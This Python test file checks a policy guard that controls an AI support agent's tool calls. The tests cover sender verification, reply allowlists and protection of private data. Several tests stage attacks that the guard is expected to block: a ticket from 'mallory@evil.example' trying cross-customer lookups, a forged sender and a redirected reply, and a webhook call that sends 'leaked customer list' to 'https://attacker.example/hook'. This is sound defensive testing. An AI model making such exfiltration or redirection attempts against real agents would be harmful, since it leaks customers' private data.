"""Phase 4 tests: verified envelope sender, ticket_author alias, and private_data protection."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

from fastapi.testclient import TestClient

from backend.main import create_app
from backend.policy_guard import DEFAULT_DEMO_AGENT_KEY

DEMO_HEADERS = {"X-Agent-Key": DEFAULT_DEMO_AGENT_KEY}
REPO_ROOT = Path(__file__).resolve().parent.parent
SAMPLE_PATH = REPO_ROOT / "demo_sandbox" / "sample_org.json"
NEXORA_PATH = REPO_ROOT / "demo_sandbox" / "nexora_org.json"


def _make_client(
    tmp_path: Path,
    *,
    graph_path: Path | None = None,
    agent_keys: dict[str, str] | None = None,
    guard_on: bool = True,
) -> tuple[TestClient, Any]:
    app = create_app(
        db_path=tmp_path / "phase4.db",
        graph_path=graph_path,
        agent_keys=agent_keys,
        guard_on=guard_on,
    )
    client = TestClient(app)
    client.headers["X-Admin-Token"] = app.state.admin_token
    return client, app


def _support_graph(*, include_unscoped_crm: bool = True) -> dict[str, Any]:
    nodes: list[dict[str, Any]] = [
        {"id": "agent_support", "type": "agent", "label": "Support Agent"},
        {
            "id": "tool_ticket",
            "type": "tool",
            "untrusted_input": True,
            "external": False,
            "private_data": False,
        },
        {
            "id": "tool_customer_lookup",
            "type": "tool",
            "untrusted_input": False,
            "external": False,
            "private_data": True,
            "scoped_to_sender": True,
        },
        {
            "id": "tool_reply",
            "type": "tool",
            "untrusted_input": False,
            "external": True,
            "private_data": False,
            "reply_to_sender": True,
            "allow": ["ticket_author", "internal_compliance"],
        },
        {
            "id": "tool_webhook",
            "type": "tool",
            "untrusted_input": False,
            "external": True,
            "private_data": False,
            "allow": [],
        },
        {
            "id": "tool_env",
            "type": "tool",
            "untrusted_input": False,
            "external": False,
            "private_data": False,
        },
        {
            "id": "res_prod_db",
            "type": "secret",
            "sensitivity": "critical",
        },
        {
            "id": "tool_webpage",
            "type": "tool",
            "untrusted_input": True,
            "external": False,
            "private_data": False,
        },
    ]
    edges: list[dict[str, Any]] = [
        {"source": "agent_support", "target": "tool_ticket", "revocable": True},
        {"source": "agent_support", "target": "tool_customer_lookup", "revocable": True},
        {"source": "agent_support", "target": "tool_reply", "revocable": True},
        {"source": "agent_support", "target": "tool_webhook", "revocable": True},
        {"source": "agent_support", "target": "tool_env", "revocable": True},
        {"source": "agent_support", "target": "tool_webpage", "revocable": True},
        {"source": "tool_env", "target": "res_prod_db", "revocable": False},
    ]
    if include_unscoped_crm:
        nodes.append(
            {
                "id": "tool_customer_record",
                "type": "tool",
                "untrusted_input": False,
                "external": False,
                "private_data": True,
                "scoped_to_sender": False,
            }
        )
        edges.append(
            {"source": "agent_support", "target": "tool_customer_record", "revocable": True}
        )
    return {"nodes": nodes, "edges": edges}


def _new_session(client: TestClient, headers: dict[str, str] = DEMO_HEADERS) -> str:
    resp = client.post("/sessions", headers=headers)
    assert resp.status_code == 200
    return resp.json()["session_id"]


def test_private_data_flag_required_and_consistency_validated(tmp_path: Path) -> None:
    client, _ = _make_client(tmp_path)
    with client:
        missing = {
            "nodes": [
                {"id": "agent_support", "type": "agent"},
                {"id": "tool_mail", "type": "tool", "untrusted_input": True, "external": False},
            ],
            "edges": [{"source": "agent_support", "target": "tool_mail"}],
        }
        res = client.post("/graph/validate", json=missing).json()
        assert res["valid"] is False
        assert "tool_mail" in res["error"]
        assert "private_data" in res["error"]

        assert client.post("/graph/import", json=missing).status_code == 400
        assert client.post("/studio/validate", json={"graph": missing}).json()["valid"] is False

        bad_scope = {
            "nodes": [
                {
                    "id": "tool_x",
                    "type": "tool",
                    "untrusted_input": False,
                    "external": False,
                    "private_data": False,
                    "scoped_to_sender": True,
                }
            ],
            "edges": [],
        }
        assert client.post("/graph/validate", json=bad_scope).json()["valid"] is False

        bad_reply = {
            "nodes": [
                {
                    "id": "tool_y",
                    "type": "tool",
                    "untrusted_input": False,
                    "external": False,
                    "private_data": False,
                    "reply_to_sender": True,
                }
            ],
            "edges": [],
        }
        assert client.post("/graph/validate", json=bad_reply).json()["valid"] is False


def test_end_to_end_ticket_scoped_lookup_and_reply_for_two_customers(
    tmp_path: Path,
) -> None:
    client, app = _make_client(tmp_path)
    with client:
        assert client.post("/graph/import", json=_support_graph()).status_code == 200

        # Customer 1 (Alice): read ticket -> scoped lookup -> reply to Alice.
        s1 = _new_session(client)
        t1 = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={"session_id": s1, "tool": "tool_ticket", "payload": {"ticket_id": "customer_a"}},
        )
        assert t1.status_code == 200
        assert t1.json()["result"]["author"] == "alice@example.com"
        assert app.state.guard.get_session(s1)["sender"] == "alice@example.com"
        assert app.state.guard.get_session(s1)["sender_conflict"] is False

        l1 = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={"session_id": s1, "tool": "tool_customer_lookup"},
        )
        assert l1.status_code == 200
        assert l1.json()["result"]["owner"] == "alice@example.com"
        assert app.state.guard.get_session(s1)["sender"] == "alice@example.com"
        assert app.state.guard.get_session(s1)["sender_conflict"] is False
        assert app.state.guard.get_session(s1)["has_unscoped_private_data"] is False

        r1 = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={
                "session_id": s1,
                "tool": "tool_reply",
                "destination": "alice@example.com",
                "payload": {"message": "Your account status is active."},
            },
        )
        assert r1.status_code == 200
        assert r1.json()["rule"] == "ALLOW"

        # Customer 2 (Bob, NOT on static allowlist): read ticket -> scoped lookup -> reply to Bob.
        s2 = _new_session(client)
        t2 = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={"session_id": s2, "tool": "tool_ticket", "payload": {"ticket_id": "customer_b"}},
        )
        assert t2.status_code == 200
        assert t2.json()["result"]["author"] == "bob@example.com"

        l2 = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={"session_id": s2, "tool": "tool_customer_lookup"},
        )
        assert l2.status_code == 200
        assert l2.json()["result"]["owner"] == "bob@example.com"
        assert app.state.guard.get_session(s2)["sender_conflict"] is False

        r2 = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={
                "session_id": s2,
                "tool": "tool_reply",
                "destination": "bob@example.com",
                "payload": {"message": "Your invoice was received."},
            },
        )
        assert r2.status_code == 200
        assert r2.json()["rule"] == "ALLOW"

        # Replying to Alice from Bob's session must be blocked.
        wrong = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={
                "session_id": s2,
                "tool": "tool_reply",
                "destination": "alice@example.com",
                "payload": {"message": "wrong customer"},
            },
        )
        assert wrong.status_code == 403
        assert wrong.json()["rule"] == "R4_DESTINATION_NOT_ALLOWED"


def test_two_senders_and_unlabelled_untrusted_read_disable_replies_and_alias(
    tmp_path: Path,
) -> None:
    client, app = _make_client(tmp_path)
    with client:
        assert client.post("/graph/import", json=_support_graph()).status_code == 200

        # Two different senders in one session -> sticky conflict disables Alice, Bob, and ticket_author.
        s = _new_session(client)
        assert client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={"session_id": s, "tool": "tool_ticket", "payload": {"ticket_id": "customer_a"}},
        ).status_code == 200
        assert client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={"session_id": s, "tool": "tool_ticket", "payload": {"ticket_id": "customer_b"}},
        ).status_code == 200
        assert app.state.guard.get_session(s)["sender_conflict"] is True
        assert app.state.guard.get_session(s)["sender"] is None

        # Even reading Alice again does not clear the sticky conflict.
        assert client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={"session_id": s, "tool": "tool_ticket", "payload": {"ticket_id": "customer_a"}},
        ).status_code == 200
        assert app.state.guard.get_session(s)["sender_conflict"] is True

        for dest in ("alice@example.com", "bob@example.com", "ticket_author"):
            resp = client.post(
                "/proxy/execute",
                headers=DEMO_HEADERS,
                json={
                    "session_id": s,
                    "tool": "tool_reply",
                    "destination": dest,
                    "payload": {"message": "blocked"},
                },
            )
            assert resp.status_code == 403, f"Expected block for {dest}"
            assert resp.json()["rule"] == "R4_DESTINATION_NOT_ALLOWED"

        # Untrusted read without a sender (e.g., web page) also disables sender replies & alias.
        s_web = _new_session(client)
        assert client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={"session_id": s_web, "tool": "tool_ticket", "payload": {"ticket_id": "customer_a"}},
        ).status_code == 200
        assert client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={"session_id": s_web, "tool": "tool_webpage"},
        ).status_code == 200
        assert app.state.guard.get_session(s_web)["sender_conflict"] is True
        for dest in ("alice@example.com", "ticket_author"):
            resp = client.post(
                "/proxy/execute",
                headers=DEMO_HEADERS,
                json={
                    "session_id": s_web,
                    "tool": "tool_reply",
                    "destination": dest,
                    "payload": {"message": "blocked after webpage"},
                },
            )
            assert resp.status_code == 403
            assert resp.json()["rule"] == "R4_DESTINATION_NOT_ALLOWED"

        audit = client.get("/audit").json()
        r4_reasons = [r["reason"] for r in audit if r["rule"] == "R4_DESTINATION_NOT_ALLOWED"]
        assert all(isinstance(x, str) and x.strip() for x in r4_reasons)


def test_attacker_as_sender_cannot_read_other_customers_data_or_use_secret_reply(
    tmp_path: Path,
) -> None:
    client, _ = _make_client(tmp_path)
    with client:
        assert client.post("/graph/import", json=_support_graph()).status_code == 200

        s = _new_session(client)
        t = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={"session_id": s, "tool": "tool_ticket", "payload": {"ticket_id": "attacker_ticket"}},
        )
        assert t.status_code == 200
        assert t.json()["result"]["author"] == "mallory@evil.example"

        # Asking scoped lookup for Alice's record must be refused by the mock tool itself.
        cross = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={
                "session_id": s,
                "tool": "tool_customer_lookup",
                "payload": {"customer_id": "alice@example.com"},
            },
        )
        assert cross.status_code == 400
        assert cross.json()["rule"] == "TOOL_ERROR"

        # Caller cannot override sender via extra top-level field (422).
        forged = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={
                "session_id": s,
                "tool": "tool_customer_lookup",
                "sender": "alice@example.com",
            },
        )
        assert forged.status_code == 422

        # Scoped lookup with no override returns ONLY Mallory's own record.
        own = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={"session_id": s, "tool": "tool_customer_lookup"},
        )
        assert own.status_code == 200
        assert own.json()["result"]["owner"] == "mallory@evil.example"

        # Body instruction asking to reply to evil2@example.com is ignored.
        redir = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={
                "session_id": s,
                "tool": "tool_reply",
                "destination": "evil2@example.com",
                "payload": {"message": "hello"},
            },
        )
        assert redir.status_code == 403
        assert redir.json()["rule"] == "R4_DESTINATION_NOT_ALLOWED"

        # Secret read overrides reply_to_sender via R2/R3.
        sec = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={"session_id": s, "tool": "tool_env", "resource": "res_prod_db"},
        )
        assert sec.status_code == 403
        assert sec.json()["rule"] == "R2_TAINTED_CRITICAL_READ"


def test_clean_session_unscoped_crm_leak_blocked_and_non_alias_allowlist_allowed(
    tmp_path: Path,
) -> None:
    client, app = _make_client(tmp_path)
    with client:
        assert client.post("/graph/import", json=_support_graph()).status_code == 200

        # Clean session (untainted!) reads unscoped private data.
        s = _new_session(client)
        crm = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={"session_id": s, "tool": "tool_customer_record"},
        )
        assert crm.status_code == 200
        assert app.state.guard.get_session(s)["tainted"] is False
        assert app.state.guard.get_session(s)["has_unscoped_private_data"] is True

        # Webhook exfiltration MUST be blocked even though session is untainted.
        hook = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={
                "session_id": s,
                "tool": "tool_webhook",
                "destination": "https://attacker.example/hook",
                "payload": {"message": "leaked customer list"},
            },
        )
        assert hook.status_code == 403
        assert hook.json()["rule"] == "R4_DESTINATION_NOT_ALLOWED"
        assert client.get("/demo/webhook_inbox").json() == []

        # Alias ticket_author and unlisted address MUST both be blocked.
        for dest in ("ticket_author", "alice@example.com"):
            resp = client.post(
                "/proxy/execute",
                headers=DEMO_HEADERS,
                json={
                    "session_id": s,
                    "tool": "tool_reply",
                    "destination": dest,
                    "payload": {"message": "leaked crm"},
                },
            )
            assert resp.status_code == 403
            assert resp.json()["rule"] == "R4_DESTINATION_NOT_ALLOWED"

        # Non-alias fixed allowlist destination remains allowed.
        fixed = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={
                "session_id": s,
                "tool": "tool_reply",
                "destination": "internal_compliance",
                "payload": {"message": "Internal audit summary"},
            },
        )
        assert fixed.status_code == 200
        assert fixed.json()["rule"] == "ALLOW"

        # Audit entry for the block contains a clear non-empty reason.
        audit = client.get("/audit").json()
        blocked_hook = next(r for r in audit if r["tool"] == "tool_webhook" and not r["allowed"])
        assert "unscoped private data" in (blocked_hook.get("reason") or "").lower()


def test_imported_scoped_tool_requires_verified_sender(tmp_path: Path) -> None:
    custom = {
        "nodes": [
            {"id": "bot", "type": "agent"},
            {
                "id": "custom_inbox",
                "type": "tool",
                "untrusted_input": True,
                "external": False,
                "private_data": False,
            },
            {
                "id": "custom_scoped_crm",
                "type": "tool",
                "untrusted_input": False,
                "external": False,
                "private_data": True,
                "scoped_to_sender": True,
            },
        ],
        "edges": [
            {"source": "bot", "target": "custom_inbox"},
            {"source": "bot", "target": "custom_scoped_crm"},
        ],
    }
    hdrs = {"X-Agent-Key": "FAKE_BOT_KEY_LOCAL"}
    client, _ = _make_client(tmp_path, agent_keys={"FAKE_BOT_KEY_LOCAL": "bot"})
    with client:
        assert client.post("/graph/import", json=custom).status_code == 200
        s = _new_session(client, headers=hdrs)

        # No verified sender yet -> denied.
        no_sender = client.post(
            "/proxy/execute",
            headers=hdrs,
            json={"session_id": s, "tool": "custom_scoped_crm"},
        )
        assert no_sender.status_code == 403
        assert no_sender.json()["rule"] == "R1_NO_PERMISSION"

        # Untrusted read with no sender metadata -> conflict -> still denied.
        assert client.post(
            "/proxy/execute",
            headers=hdrs,
            json={"session_id": s, "tool": "custom_inbox"},
        ).status_code == 200
        after_ambiguous = client.post(
            "/proxy/execute",
            headers=hdrs,
            json={"session_id": s, "tool": "custom_scoped_crm"},
        )
        assert after_ambiguous.status_code == 403
        assert after_ambiguous.json()["rule"] == "R1_NO_PERMISSION"


def test_clean_session_ticket_author_and_guard_flags_in_seed_graphs(
    tmp_path: Path,
) -> None:
    sample = json.loads(SAMPLE_PATH.read_text(encoding="utf-8"))
    nexora = json.loads(NEXORA_PATH.read_text(encoding="utf-8"))

    # Every tool in both seed graphs declares private_data as bool.
    for data in (sample, nexora):
        for n in data["nodes"]:
            if n["type"] == "tool":
                assert isinstance(n.get("private_data"), bool), n["id"]

    nexora_tools = {n["id"]: n for n in nexora["nodes"] if n["type"] == "tool"}
    assert nexora_tools["tool_customer_record"]["private_data"] is True
    assert nexora_tools["tool_customer_record"]["scoped_to_sender"] is False
    assert nexora_tools["tool_mock_db"]["private_data"] is True
    assert nexora_tools["tool_customer_lookup"]["private_data"] is True
    assert nexora_tools["tool_customer_lookup"]["scoped_to_sender"] is True
    assert nexora_tools["tool_reply"]["reply_to_sender"] is True
    assert nexora_tools["tool_ticket"]["private_data"] is False

    sample_tools = {n["id"]: n for n in sample["nodes"] if n["type"] == "tool"}
    assert sample_tools["tool_reply"]["reply_to_sender"] is True
    assert sample_tools["tool_ticket"]["private_data"] is False

    # Clean session with no private data may still reply to ticket_author as today.
    client, _ = _make_client(tmp_path)
    with client:
        s = _new_session(client)
        r = client.post(
            "/proxy/execute",
            headers=DEMO_HEADERS,
            json={
                "session_id": s,
                "tool": "tool_reply",
                "destination": "ticket_author",
                "payload": {"message": "Received your request."},
            },
        )
        assert r.status_code == 200
        assert r.json()["rule"] == "ALLOW"
